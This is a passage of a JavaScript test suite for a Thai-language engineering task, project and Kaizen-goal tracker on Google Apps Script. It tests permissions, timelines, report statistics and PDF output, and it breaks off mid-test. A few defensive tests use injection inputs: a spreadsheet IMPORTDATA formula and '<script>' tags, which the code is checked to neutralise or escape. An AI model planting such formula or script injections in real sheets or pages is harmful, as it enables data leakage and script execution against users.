  assert.ok(/ผู้รับผิดชอบ: วิศวกรหนึ่ง → วิศวกรสอง/.test(log[log.length - 1]["ข้อความ"]) && log[log.length - 1]["ชนิด"] === "แก้ไข", "ผู้จัดการย้ายงานได้ และลงไทม์ไลน์");
  m.g.apiEngSaveTask("lead", T({ id: "ENG-26-001", owner: "วิศวกรหนึ่ง", status: "กำลังทำ", pct: 30 }));

  // ไม่มีการเปลี่ยน = ไม่ลงไทม์ไลน์ซ้ำ
  const n0 = J(m.g.apiEngLog("lead", "ENG-26-001")).length;
  m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", status: "กำลังทำ", pct: 30 }));
  assert.strictEqual(J(m.g.apiEngLog("lead", "ENG-26-001")).length, n0);

  // เสร็จ: pct=100 + เวลาปิด · เปิดใหม่: เวลาปิดหาย
  r = J(m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", status: "เสร็จ", pct: 40 })));
  assert.deepStrictEqual([r["ความคืบหน้า"], !!r["เสร็จเมื่อ"]], [100, true]);
  const doneAt = r["เสร็จเมื่อ"];
  assert.strictEqual(J(m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", status: "เสร็จ", pct: 100, note: "แก้คำผิด" })))["เสร็จเมื่อ"], doneAt, "แก้ทีหลังเวลาปิดเดิมไม่เลื่อน");
  assert.strictEqual(J(m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", status: "ติดขัด", pct: 60 })))["เสร็จเมื่อ"], "");

  // ยกเลิก: ต้องมีเหตุผล · เหตุผลลงไทม์ไลน์ · ไม่มีลบ
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", status: "ยกเลิก", pct: 60 })), /ต้องระบุเหตุผลที่ยกเลิก/);
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", status: "ยกเลิก", reason: "ก" })), /ต้องระบุเหตุผลที่ยกเลิก/);
  m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", status: "ยกเลิก", pct: 60, reason: "ลูกค้ายกเลิกโครงการ" }));
  log = J(m.g.apiEngLog("lead", "ENG-26-001"));
  assert.ok(/เหตุผล: ลูกค้ายกเลิกโครงการ/.test(log[log.length - 1]["ข้อความ"]));
  const rowsBefore = m.sheets["ENG-งาน"].data.length;
  m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", status: "ยกเลิก", pct: 60, note: "เพิ่มบันทึกหลังยกเลิก" }));
  assert.strictEqual(m.sheets["ENG-งาน"].data.length, rowsBefore, "ยกเลิกแล้วแก้ต่อไม่ต้องกรอกเหตุผลซ้ำ และไม่เพิ่มแถว");

  // ความเห็น: ใครที่เข้าได้ก็ใส่ได้ แม้ไม่ใช่งานตัวเอง
  m.g.apiEngNote("eng2", "ENG-26-001", "  ลองใช้ปั๊มรุ่นอื่นไหม  ");
  log = J(m.g.apiEngLog("eng2", "ENG-26-001"));
  assert.deepStrictEqual([log[log.length - 1]["ชนิด"], log[log.length - 1]["ข้อความ"], log[log.length - 1]["ผู้บันทึก"]], ["ความเห็น", "ลองใช้ปั๊มรุ่นอื่นไหม", "วิศวกรสอง"]);
  assert.throws(() => m.g.apiEngNote("eng2", "ENG-26-001", "  "), /ต้องระบุความเห็น/);
  assert.throws(() => m.g.apiEngNote("eng2", "ENG-26-099", "x"), /ไม่พบงาน/);
  assert.throws(() => m.g.apiEngNote("eng2", "ENG-26-001", "ก".repeat(501)), /ยาวเกิน/);
  // กันสูตรหลุดลงชีต
  m.g.apiEngNote("eng2", "ENG-26-001", "=IMPORTDATA(\"x\")");
  assert.strictEqual(J(m.g.apiEngLog("eng2", "ENG-26-001")).pop()["ข้อความ"][0], "'");

  // โปรเจค + งานย่อย + รอหลังงานอื่น (โครงเดียวกับ R&D) — ใช้ฟังก์ชันตรวจ rdAfterCheck_ ตัวเดียวกัน
  const P = (extra) => Object.assign({ name: "ติดตั้งสาย UV 3", type: "ติดตั้ง/ย้ายเครื่อง", machine: "UV 1", owner: "วิศวกรหนึ่ง", priority: "ด่วน", status: "วางแผน", start: "2026-10-20", due: "2026-12-20", note: "โครงการ" }, extra);
  const pj = J(m.g.apiEngSaveProject("eng1", P()));
  assert.deepStrictEqual([pj["รหัสโปรเจค"], pj["สร้างโดย"], pj["สถานะ"]], ["ENG-P-26-01", "วิศวกรหนึ่ง", "วางแผน"]);
  assert.throws(() => m.g.apiEngSaveProject("eng1", P({ owner: "วิศวกรสอง" })), /สร้างโปรเจคให้ตัวเองเท่านั้น/);
  const pj2 = J(m.g.apiEngSaveProject("lead", P({ name: "ทำ WI ทั้งไลน์", owner: "วิศวกรสอง", machine: "" })));
  assert.deepStrictEqual([pj2["รหัสโปรเจค"], pj2["ผู้รับผิดชอบ"]], ["ENG-P-26-02", "วิศวกรสอง"]);
  [[P({ name: " " }), /ต้องระบุชื่อโปรเจค/], [P({ status: "เสร็จสิ้น" }), /สถานะ/], [P({ start: "2026-12-30", due: "2026-12-01" }), /ไม่ก่อนวันเริ่ม/],
   [P({ machine: "เครื่องผี" }), /ไม่พบเครื่องจักร/], [P({ status: "ยกเลิก" }), /สร้างโปรเจคใหม่เป็นสถานะยกเลิกไม่ได้|เหตุผล/], [P({ id: "ENG-P-26-99" }), /ไม่พบโปรเจค/]
  ].forEach(([x, re]) => assert.throws(() => m.g.apiEngSaveProject("lead", x), re, JSON.stringify(x)));
  assert.throws(() => m.g.apiEngSaveProject("eng2", P({ id: "ENG-P-26-01" })), /แก้ได้เฉพาะโปรเจคของตัวเอง/);
  assert.throws(() => m.g.apiEngSaveProject("eng1", P({ id: "ENG-P-26-01", owner: "วิศวกรสอง" })), /เปลี่ยนผู้รับผิดชอบได้เฉพาะผู้จัดการ/);
  let pb = J(m.g.apiEngBoard("eng2"));
  assert.deepStrictEqual([pb.projects.length, pb.opts.pstatus], [2, ["วางแผน", "กำลังทำ", "พักไว้", "เสร็จ", "ยกเลิก"]], "ทุกคนเห็นทุกโปรเจค");
  m.g.apiEngSaveProject("eng1", P({ id: "ENG-P-26-01", status: "กำลังทำ", update: "เริ่มสำรวจหน้างาน" }));
  log = J(m.g.apiEngLog("lead", "ENG-P-26-01"));
  assert.deepStrictEqual(log.map((x) => x["ชนิด"]), ["สร้างโปรเจค", "เปลี่ยนสถานะ", "อัปเดต"], "โปรเจคมีไทม์ไลน์ของตัวเอง");
  m.g.apiEngNote("eng2", "ENG-P-26-01", "ขอดูแบบด้วย");
  assert.strictEqual(J(m.g.apiEngLog("eng2", "ENG-P-26-01")).pop()["ข้อความ"], "ขอดูแบบด้วย", "ใส่ความเห็นโปรเจคของคนอื่นได้");
  assert.throws(() => m.g.apiEngNote("eng2", "ENG-P-26-77", "x"), /ไม่พบโปรเจค/);

  // งานย่อย: ผูกโปรเจค · เปลี่ยนโปรเจคทีหลังไม่ได้ · เพิ่มงานของตัวเองในโปรเจคคนอื่นได้
  const t1 = J(m.g.apiEngSaveTask("eng1", T({ name: "สำรวจหน้างาน", project: "ENG-P-26-01" })));
  assert.strictEqual(t1["รหัสโปรเจค"], "ENG-P-26-01");
  const t2 = J(m.g.apiEngSaveTask("eng1", T({ name: "สั่งสายไฟ", project: "ENG-P-26-01", after: t1["รหัสงาน"] })));
  assert.strictEqual(t2["รอหลังจากงาน"], t1["รหัสงาน"]);
  const t3 = J(m.g.apiEngSaveTask("eng2", T({ name: "ทำ WI", owner: "วิศวกรสอง", project: "ENG-P-26-01", machine: "" })));
  assert.strictEqual(t3["ผู้รับผิดชอบ"], "วิศวกรสอง");
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ project: "ENG-P-26-99" })), /ไม่พบโปรเจค/);
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ after: t1["รหัสงาน"] })), /ไม่อยู่ในโปรเจค/, "งานเดี่ยวรองานอื่นไม่ได้");
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ project: "ENG-P-26-02", after: t1["รหัสงาน"] })), /ไม่อยู่ในโปรเจคนี้/, "รองานต่างโปรเจคไม่ได้");
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ id: t1["รหัสงาน"], project: "ENG-P-26-01", after: t1["รหัสงาน"] })), /รอตัวเองไม่ได้/);
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ id: t1["รหัสงาน"], project: "ENG-P-26-01", after: t2["รหัสงาน"] })), /วงกลม/, "รอกันเป็นวงกลมไม่ได้");
  assert.strictEqual(J(m.g.apiEngSaveTask("eng1", T({ id: t2["รหัสงาน"], project: "ENG-P-26-02", after: t1["รหัสงาน"] })))["รหัสโปรเจค"], "ENG-P-26-01", "แก้งานแล้วโปรเจคเดิมไม่เปลี่ยน");
  log = J(m.g.apiEngLog("lead", t2["รหัสงาน"]));
  assert.ok(/โปรเจค ENG-P-26-01/.test(log[0]["ข้อความ"]), "ไทม์ไลน์งานบอกโปรเจค");
  m.g.apiEngSaveTask("eng1", T({ id: t2["รหัสงาน"], name: "สั่งสายไฟ", after: "" }));
  assert.ok(/รอหลังจากงาน: ENG-26-\d+ → -/.test(J(m.g.apiEngLog("lead", t2["รหัสงาน"])).pop()["ข้อความ"]), "เปลี่ยนงานที่รอลงไทม์ไลน์");
  // โปรเจคยกเลิกแล้วเพิ่มงานไม่ได้ · ต้องมีเหตุผล
  assert.throws(() => m.g.apiEngSaveProject("eng1", P({ id: "ENG-P-26-01", status: "ยกเลิก" })), /ต้องระบุเหตุผลที่ยกเลิก/);
  m.g.apiEngSaveProject("eng1", P({ id: "ENG-P-26-01", status: "ยกเลิก", reason: "งบถูกตัด" }));
  assert.ok(/เหตุผล: งบถูกตัด/.test(J(m.g.apiEngLog("lead", "ENG-P-26-01")).pop()["ข้อความ"]));
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ name: "งานใหม่", project: "ENG-P-26-01" })), /ยกเลิกแล้ว เพิ่มงานไม่ได้/);
  assert.ok(m.audits.some((x) => x.a === "โปรเจควิศวกร (เพิ่ม)") && m.audits.some((x) => x.a === "โปรเจควิศวกร (แก้)"), "โปรเจคลง Audit");
  assert.strictEqual(m.sheets["RD-Log"], undefined, "โปรเจควิศวกรต้องไม่เขียนลง RD-Log หรือชีต RD-โปรเจค");
  assert.strictEqual(m.sheets["RD-โปรเจค"], undefined);

  // รายงานผลงาน: สิทธิ์ · ตัวเลข · ช่วงวันที่ · กันโค้ดแฝง
  {
    const R = mk();
    R.g.Utilities = { newBlob: (h, mime, name) => ({ html: h, getAs: () => ({ setName: (n) => ({ getName: () => n, getBytes: () => [1, 2, 3], html: h }) }) }), base64Encode: () => "AQID" };
    let lastHtml = "";
    R.g.Utilities.newBlob = (h) => { lastHtml = h; return { getAs: () => ({ setName: (n) => ({ getName: () => n, getBytes: () => [1, 2, 3] }) }) }; };
    const mkTask = (who, p) => J(R.g.apiEngSaveTask(who, T(Object.assign({ machine: "", ticket: "", note: "" }, p))));
    const setCell = (id, col, val) => { const sh = R.sheets["ENG-งาน"].data, ci = sh[0].indexOf(col), row = sh.find((r) => r[0] === id); row[ci] = val; };
    const PJ = J(R.g.apiEngSaveProject("eng1", { name: "โครงการ <b>ใหญ่</b>", owner: "วิศวกรหนึ่ง", type: "ปรับปรุงเครื่องจักร", status: "กำลังทำ", start: "2026-01-05", due: "2026-12-30" }));
    const a = mkTask("eng1", { name: "ตรงเวลา", project: PJ["รหัสโปรเจค"], status: "เสร็จ", start: "2026-02-01", due: "2026-02-10" });
    const b = mkTask("eng1", { name: "ช้า", project: PJ["รหัสโปรเจค"], status: "เสร็จ", start: "2026-03-01", due: "2026-03-10" });
    const c = mkTask("eng1", { name: "เลยกำหนด", status: "กำลังทำ", pct: 40, start: "2026-09-01", due: "2026-10-01" });
    const dd = mkTask("eng1", { name: "ไม่มีกำหนด", status: "เสร็จ", start: "2026-04-01", due: "" });
    const old = mkTask("eng1", { name: "ปีก่อน", status: "เสร็จ", start: "2025-02-01", due: "2025-02-10" });
    const cx = mkTask("eng1", { name: "ยกเลิกแล้ว", status: "ยังไม่เริ่ม", start: "2026-05-01", due: "2026-05-30" });
    R.g.apiEngSaveTask("eng1", T({ id: cx["รหัสงาน"], name: "ยกเลิกแล้ว", status: "ยกเลิก", reason: "ลูกค้ายกเลิก", machine: "", ticket: "", note: "" }));
    const other = mkTask("lead", { name: "ของคนอื่น", owner: "วิศวกรสอง", status: "เสร็จ", start: "2026-02-01", due: "2026-02-10" });
    setCell(a["รหัสงาน"], "เสร็จเมื่อ", "2026-02-09T03:00:00.000Z");
    setCell(b["รหัสงาน"], "เสร็จเมื่อ", "2026-03-15T03:00:00.000Z");
    setCell(dd["รหัสงาน"], "เสร็จเมื่อ", "2026-04-20T03:00:00.000Z");
    setCell(old["รหัสงาน"], "เสร็จเมื่อ", "2025-02-09T03:00:00.000Z");
    setCell(other["รหัสงาน"], "เสร็จเมื่อ", "2026-02-12T03:00:00.000Z");
    R.g.apiEngNote("eng1", a["รหัสงาน"], "ส่งมอบแล้ว <script>x</script>");
    const Y = { from: "2026-01-01", to: "2026-12-31" };

    // สิทธิ์: วิศวกรออกของคนอื่นไม่ได้ · เว้นว่าง = ของตัวเอง · ผู้จัดการเลือกใครหรือทั้งทีม
    assert.throws(() => R.g.apiEngReportData("eng2", Object.assign({ who: "วิศวกรหนึ่ง" }, Y)), /ออกรายงานได้เฉพาะของตัวเอง/);
    assert.strictEqual(J(R.g.apiEngReportData("eng2", Y)).who, "วิศวกรสอง", "วิศวกรไม่ระบุชื่อ = ของตัวเอง ไม่ใช่ทั้งทีม");
    assert.strictEqual(J(R.g.apiEngReportData("eng1", Object.assign({ who: "" }, Y))).byPerson.length, 0);
    const team = J(R.g.apiEngReportData("lead", Y));
    assert.deepStrictEqual(team.byPerson.map((p) => p.name), ["วิศวกรสอง", "วิศวกรหนึ่ง"], "ผู้จัดการเห็นทั้งทีมแยกรายคน");
    assert.strictEqual(J(R.g.apiEngReportData("lead", Object.assign({ who: "วิศวกรสอง" }, Y))).summary.tasks, 1);

    // ตัวเลข (วิศวกรหนึ่ง ปี 2026): เสร็จ 3 (ตรงเวลา/ช้า/ไม่มีกำหนด) · มีกำหนด 2 ตรงเวลา 1 = 50% · ยังเปิด 1 เลยกำหนด 20 วัน · ยกเลิก 1 · งานปีก่อนไม่นับ
    const d = J(R.g.apiEngReportData("eng1", Y)), S = d.summary;
    assert.deepStrictEqual([S.tasks, S.cancelled, S.done, S.timed, S.onTime, S.onTimePct, S.open, S.overdue, S.avgProgressOpen], [4, 1, 3, 2, 1, 50, 1, 1, 40]);
    const all = d.projects.flatMap((p) => p.tasks).concat(d.standalone), by = (n) => all.find((x) => x.name === n);
    assert.deepStrictEqual([by("ตรงเวลา").result, by("ช้า").result, by("เลยกำหนด").result, by("ไม่มีกำหนด").result], ["ตรงเวลา", "ช้า 5 วัน", "เลยกำหนด 20 วัน", "-"]);
    assert.ok(!all.some((x) => x.name === "ปีก่อน" || x.name === "ของคนอื่น"), "ไม่ปนงานนอกช่วงหรือของคนอื่น");
    assert.strictEqual(by("ตรงเวลา").doneDay, "2026-02-09", "วันที่ปิดงานเป็นเวลาไทย");
    const F = (done, due) => J(R.g.engTaskFacts_({ "สถานะ": "เสร็จ", "กำหนดเสร็จ": due, "เสร็จเมื่อ": done, "วันเริ่ม": "2026-06-01" }, "2026-10-21"));
    assert.deepStrictEqual([F("2026-06-10T10:00:00.000Z", "2026-06-10").result, F("2026-06-10T18:00:00.000Z", "2026-06-10").result], ["ตรงเวลา", "ช้า 1 วัน"], "ปิดวันสุดท้ายนับตรงเวลา · ข้ามเที่ยงคืนเวลาไทยนับช้า");
    assert.deepStrictEqual([d.projectCount, d.projects[0].tasks.length, d.projects[0].pct, d.standalone.length], [1, 2, 100, 3]);
    // ช่วงสั้น ๆ: เฉพาะที่ซ้อนกับช่วง
    const q1 = J(R.g.apiEngReportData("eng1", { from: "2026-02-01", to: "2026-02-28" }));
    assert.deepStrictEqual([q1.summary.tasks, q1.summary.done, q1.summary.onTimePct], [1, 1, 100]);
    assert.strictEqual(J(R.g.apiEngReportData("eng1", { from: "2025-02-01", to: "2025-02-28" })).summary.done, 1, "ปีก่อนมีงานของมันเอง");
    // งานที่เสร็จแล้วแต่ไม่มีวันที่ปิด (ข้อมูลเก่า) ต้องไม่ถูกนับเป็นเสร็จในช่วง
    setCell(dd["รหัสงาน"], "เสร็จเมื่อ", "");
    assert.strictEqual(J(R.g.apiEngReportData("eng1", Y)).summary.done, 2);

    // ตรวจค่าที่ส่งมา
    [[{ from: "", to: "2026-12-31" }, /ต้องระบุช่วงวันที่/], [{ from: "2026-05-01", to: "2026-04-01" }, /ไม่ก่อนวันที่เริ่ม/], [{ from: "2026-02-30", to: "2026-12-31" }, /วันที่เริ่มรายงาน/],
     [{ from: "2020-01-01", to: "2026-12-31" }, /ยาวเกิน 2 ปี/]].forEach(([o, re]) => assert.throws(() => R.g.apiEngReportData("lead", o), re, JSON.stringify(o)));

    // PDF: ข้อความผู้ใช้ผ่าน esc · มีนิยามตัวเลข · ตัวเลขตรงกับ Excel · ปิดส่วน Gantt/ประวัติได้ · บันทึก Audit
    const nAudit = R.audits.length;
    const pdf = J(R.g.apiEngReportPdf("eng1", Y));
    assert.deepStrictEqual([pdf.name, pdf.base64], ["รายงานผลงานวิศวกร_วิศวกรหนึ่ง_2026-01-01_2026-12-31.pdf", "AQID"]);
    assert.ok(!/<b>ใหญ่<\/b>|<script>/.test(lastHtml) && /&lt;b&gt;ใหญ่&lt;\/b&gt;/.test(lastHtml) && /&lt;script&gt;x&lt;\/script&gt;/.test(lastHtml), "ข้อความผู้ใช้ต้องถูก escape ก่อนลง PDF");
    assert.ok(/นิยามตัวเลข/.test(lastHtml) && /ตรงเวลา: วันที่ปิดงาน ไม่เกินกำหนดเสร็จ/.test(lastHtml) && />50%</.test(lastHtml) && /ไทม์ไลน์ \(Gantt\)/.test(lastHtml) && /ส่งมอบแล้ว/.test(lastHtml));
    R.g.apiEngReportPdf("eng1", Object.assign({ gantt: false, history: false }, Y));
    assert.ok(!/ไทม์ไลน์ \(Gantt\)|บันทึกความคืบหน้าและประวัติงาน/.test(lastHtml), "ปิด Gantt/ประวัติได้");
    assert.strictEqual(J(R.g.apiEngReportData("eng1", Object.assign({ history: false }, Y))).history.length, 0);
    assert.ok(R.audits.slice(nAudit).every((x) => /^ออกรายงานผลงานวิศวกร/.test(x.a)) && R.audits.length - nAudit === 3, "ออกรายงานทุกครั้งลง Audit");
    R.g.apiEngReportPdf("lead", Object.assign({ who: "" }, Y));
    assert.ok(/แยกรายบุคคล/.test(lastHtml) && /ทั้งทีมวิศวกร/.test(lastHtml), "ฉบับทั้งทีมมีตารางรายบุคคล");
    // ชื่อ/ตำแหน่งบนหัวรายงาน: พิมพ์เองได้ · ว่าง = ใช้ชื่อบัญชี · escape · จำกัดความยาว
    R.g.apiEngReportPdf("eng1", Object.assign({ name: "นายสมชาย <i>ใจดี</i>", position: "วิศวกรเครื่องกล" }, Y));
    assert.ok(/ชื่อ: <b>นายสมชาย &lt;i&gt;ใจดี&lt;\/i&gt;<\/b> · ตำแหน่ง: วิศวกรเครื่องกล/.test(lastHtml) && !/<i>ใจดี/.test(lastHtml), "ชื่อ+ตำแหน่งบนหัวรายงาน และถูก escape");
    R.g.apiEngReportPdf("eng1", Y);
    assert.ok(/ชื่อ: <b>วิศวกรหนึ่ง<\/b>/.test(lastHtml) && !/ตำแหน่ง:/.test(lastHtml), "ไม่กรอก = ใช้ชื่อบัญชี ไม่มีบรรทัดตำแหน่ง");
    const dn = J(R.g.apiEngReportData("eng1", Object.assign({ name: "ก", position: "ข" }, Y)));
    assert.deepStrictEqual([dn.name, dn.position, dn.who], ["ก", "ข", "วิศวกรหนึ่ง"], "ชื่อที่พิมพ์ไม่เปลี่ยนตัวกรองงาน (ยังเป็นบัญชีตัวเอง)");
    assert.throws(() => R.g.apiEngReportData("eng1", Object.assign({ name: "ก".repeat(81) }, Y)), /ยาวเกิน/);
    assert.throws(() => R.g.apiEngReportData("eng1", Object.assign({ position: "ก".repeat(81) }, Y)), /ยาวเกิน/);
    // ตัวอย่างสรุป: ตัวเลขเท่ารายงานจริง · ไม่ลง Audit · สิทธิ์/ตรวจช่วงเหมือนกัน
    const nA2 = R.audits.length, pv = J(R.g.apiEngReportPreview("eng1", Y)), full = J(R.g.apiEngReportData("eng1", Y));
    assert.deepStrictEqual([pv.projects, pv.tasks, pv.done, pv.onTimePct, pv.overdue], [full.projectCount, full.summary.tasks, full.summary.done, full.summary.onTimePct, full.summary.overdue], "ตัวอย่างตรงกับรายงานจริง");
    assert.strictEqual(R.audits.length - nA2, 1, "ตัวอย่างไม่ลง Audit (มีแค่การออกรายงานจริงครั้งเดียว)");
    assert.throws(() => R.g.apiEngReportPreview("eng2", Object.assign({ who: "วิศวกรหนึ่ง" }, Y)), /ออกรายงานได้เฉพาะของตัวเอง/);
    assert.throws(() => R.g.apiEngReportPreview("lead", { from: "2026-05-01", to: "2026-04-01" }), /ไม่ก่อนวันที่เริ่ม/);
    const none = J(R.g.apiEngReportData("eng1", { from: "2030-01-01", to: "2030-01-31" }));
    assert.deepStrictEqual([none.summary.tasks, none.summary.onTimePct, none.projects.length], [0, null, 0], "ช่วงที่ไม่มีงานต้องไม่พัง");
    R.g.apiEngReportPdf("eng1", { from: "2030-01-01", to: "2030-01-31" });
    assert.ok(/ไม่มีงานในช่วงรายงาน/.test(lastHtml));
  }

  // เปลี่ยนสถานะด่วน (quick status)
  {
    const Q = mk();
    const J2 = (o) => JSON.parse(JSON.stringify(o));
    const own = J2(Q.g.apiEngSaveTask("eng1", T({ name: "งานด่วน", status: "ยังไม่เริ่ม", machine: "UV 1" })));
    const oth = J2(Q.g.apiEngSaveTask("lead", T({ name: "ของคนอื่น", owner: "วิศวกรสอง", machine: "" })));
    ["tech", "mt", "tv", "nobody"].forEach((tk) => assert.throws(() => Q.g.apiEngSetStatus(tk, own["รหัสงาน"], "กำลังทำ"), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "quick " + tk));
    assert.throws(() => Q.g.apiEngSetStatus("eng1", oth["รหัสงาน"], "กำลังทำ"), /แก้ได้เฉพาะงานของตัวเอง/, "วิศวกรเปลี่ยนสถานะงานคนอื่นไม่ได้");
    assert.strictEqual(J2(Q.g.apiEngSetStatus("lead", oth["รหัสงาน"], "กำลังทำ"))["สถานะ"], "กำลังทำ", "ผู้จัดการเปลี่ยนงานใครก็ได้");
    assert.throws(() => Q.g.apiEngSetStatus("eng1", own["รหัสงาน"], "ยกเลิก"), /สถานะ/, "ยกเลิกต้องผ่านฟอร์ม (ต้องมีเหตุผล)");
    assert.throws(() => Q.g.apiEngSetStatus("eng1", own["รหัสงาน"], "มั่ว"), /สถานะ/);
    assert.throws(() => Q.g.apiEngSetStatus("eng1", "ENG-26-099", "เสร็จ"), /ไม่พบงาน/);
    // เสร็จ: pct 100 + เวลาปิด · ช่องอื่นไม่เปลี่ยน · ลงไทม์ไลน์ + Audit
    const nA = Q.audits.length;
    let r = J2(Q.g.apiEngSetStatus("eng1", own["รหัสงาน"], "เสร็จ"));
    assert.deepStrictEqual([r["สถานะ"], r["ความคืบหน้า"], !!r["เสร็จเมื่อ"], r["ชื่องาน"], r["เครื่องจักร"], r["ผู้รับผิดชอบ"], r["กำหนดเสร็จ"]], ["เสร็จ", 100, true, "งานด่วน", "UV 1", "วิศวกรหนึ่ง", "2026-11-15"]);
    const lg = J2(Q.g.apiEngLog("lead", own["รหัสงาน"])).pop();
    assert.ok(lg["ชนิด"] === "เปลี่ยนสถานะ" && /สถานะ: ยังไม่เริ่ม → เสร็จ/.test(lg["ข้อความ"]) && /ความคืบหน้า: 0% → 100%/.test(lg["ข้อความ"]) && lg["ผู้บันทึก"] === "วิศวกรหนึ่ง");
    assert.ok(Q.audits.length === nA + 1 && Q.audits[nA].a === "งานวิศวกร (แก้)", "ลง Audit");
    // กดซ้ำสถานะเดิม = ไม่มีอะไรเกิดขึ้น (ไม่ลงไทม์ไลน์/Audit ซ้ำ ไม่ขยับเวลาปิด)
    const n1 = J2(Q.g.apiEngLog("lead", own["รหัสงาน"])).length;
    assert.strictEqual(J2(Q.g.apiEngSetStatus("eng1", own["รหัสงาน"], "เสร็จ"))["เสร็จเมื่อ"], r["เสร็จเมื่อ"]);
    assert.ok(J2(Q.g.apiEngLog("lead", own["รหัสงาน"])).length === n1 && Q.audits.length === nA + 1);
    // เปิดงานใหม่: เวลาปิดหาย แต่ความคืบหน้าคงเดิม (ไม่เดาเลขเอง)
    r = J2(Q.g.apiEngSetStatus("eng1", own["รหัสงาน"], "ติดขัด"));
    assert.deepStrictEqual([r["สถานะ"], r["เสร็จเมื่อ"], r["ความคืบหน้า"]], ["ติดขัด", "", 100]);
    // ย้อนกลับ: ส่ง % เดิมมาด้วย → คืนสถานะ + ความคืบหน้าเดิม เวลาปิดหาย · ตรวจค่า %
    const u1 = J2(Q.g.apiEngSaveTask("eng1", T({ name: "ย้อนกลับได้", status: "กำลังทำ", pct: 40, machine: "" })));
    assert.strictEqual(J2(Q.g.apiEngSetStatus("eng1", u1["รหัสงาน"], "เสร็จ"))["ความคืบหน้า"], 100);
    r = J2(Q.g.apiEngSetStatus("eng1", u1["รหัสงาน"], "กำลังทำ", 40));
    assert.deepStrictEqual([r["สถานะ"], r["ความคืบหน้า"], r["เสร็จเมื่อ"]], ["กำลังทำ", 40, ""], "ย้อนกลับแล้ว % เดิมกลับมา");
    assert.strictEqual(J2(Q.g.apiEngSetStatus("eng1", u1["รหัสงาน"], "เสร็จ", 5))["ความคืบหน้า"], 100, "สถานะเสร็จเป็น 100% เสมอ ไม่ว่า % ที่ส่งมา");
    assert.throws(() => Q.g.apiEngSetStatus("eng1", u1["รหัสงาน"], "ติดขัด", 101), /ความคืบหน้า/);
    assert.strictEqual(J2(Q.g.apiEngSetStatus("eng1", u1["รหัสงาน"], "ติดขัด"))["ความคืบหน้า"], 100, "ไม่ส่ง % = คงค่าเดิม (ไม่เดาเอง)");
    // งานยกเลิกแล้ว ใช้ทางลัดไม่ได้
    Q.g.apiEngSaveTask("eng1", T({ id: own["รหัสงาน"], name: "งานด่วน", status: "ยกเลิก", reason: "เลิกทำ", machine: "UV 1" }));
    assert.throws(() => Q.g.apiEngSetStatus("eng1", own["รหัสงาน"], "กำลังทำ"), /ยกเลิกแล้ว/);
    // เครื่องจักรที่ถูกลบจากทะเบียนทีหลัง ต้องไม่ขวางการเปลี่ยนสถานะด่วน (ต่างจากฟอร์มแก้ที่ตรวจเครื่อง)
    const mm = J2(Q.g.apiEngSaveTask("eng1", T({ name: "เครื่องเก่า", machine: "UV 1" })));
    Q.g.assertKnownMachine_ = () => { throw new Error("ไม่พบเครื่องจักร"); };
    assert.strictEqual(J2(Q.g.apiEngSetStatus("eng1", mm["รหัสงาน"], "กำลังทำ"))["สถานะ"], "กำลังทำ");
  }

  // ═══ Kaizen: เป้าหมายต่อโปรเจค (Task 2) ═══
  {
    const Q = mk();
    Q.g.cfg_ = (k, d) => d;
    const G = (extra) => Object.assign({ project: pid, metric: "Downtime", unit: "%", dir: "ลด", source: "%Breakdown ทั้งโรงงาน", group: "", baseline: 15, target: 10 }, extra);
    const pid = J(Q.g.apiEngSaveProject("eng1", P({ machine: "UV 1" })))["รหัสโปรเจค"];
    const pidNoMach = J(Q.g.apiEngSaveProject("lead", P({ name: "ไม่มีเครื่อง", owner: "วิศวกรสอง", machine: "" })))["รหัสโปรเจค"];
    const goalRows = () => (Q.sheets["ENG-รอบเป้า"] ? Q.sheets["ENG-รอบเป้า"].data.length : 0);
    ["tech", "mt", "tv", "nobody"].forEach((tk) => assert.throws(() => Q.g.apiEngSaveGoal(tk, G()), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "goal " + tk));
    assert.strictEqual(goalRows(), 0, "ผู้ไม่มีสิทธิ์ไม่ทำให้เกิดชีต");
    assert.throws(() => Q.g.apiEngSaveGoal("eng2", G()), /แก้ได้เฉพาะโปรเจคของตัวเอง/, "วิศวกรตั้งเป้าให้โปรเจคคนอื่นไม่ได้");

    // ตั้งเป้ารอบ 1: เริ่มวัดเดือนเต็มแรกหลังวันนี้ (mock วันนี้ 2026-10-21)
    const g1 = J(Q.g.apiEngSaveGoal("eng1", G()));
    assert.deepStrictEqual([g1["รหัสรอบ"], g1["รอบ"], g1["ระยะ"], g1["เริ่มวัดเดือน"], g1["ทิศทาง"], g1["เป้า"], g1["ค่าก่อนทำ"], g1["ตั้งโดย"]], [pid + "#1", 1, "กำลังปรับปรุง", "2026-11", "ลด", 10, 15, "วิศวกรหนึ่ง"]);
    assert.ok(Q.audits.some((x) => x.a === "เป้า Kaizen (เพิ่ม)") && J(Q.g.apiEngLog("lead", pid)).some((x) => x["ชนิด"] === "ตั้งเป้า"), "ลง Audit และไทม์ไลน์ 'ตั้งเป้า'");
    assert.strictEqual(goalRows(), 2);

    // ค่าผิด: ปฏิเสธ ชีตไม่ถูกเขียน
    [[G({ dir: "มั่ว" }), /ทิศทาง/], [G({ source: "มั่ว" }), /แหล่งค่า/], [G({ group: "กลุ่มผี" }), /กลุ่มเครื่อง/],
     [G({ project: pidNoMach, source: "ชั่วโมงหยุดเครื่องที่ผูกโปรเจค" }), /ต้องผูกเครื่องจักร/], [G({ project: pidNoMach, source: "%Breakdown เครื่องที่ผูกโปรเจค" }), /ต้องผูกเครื่องจักร/],
     [G({ project: pidNoMach, source: "จำนวนครั้งที่เครื่องเสีย" }), /ต้องผูกเครื่องจักร/], [G({ project: "ENG-P-26-99" }), /ไม่พบโปรเจค/], [G({ metric: " " }), /ต้องระบุตัวชี้วัด/],
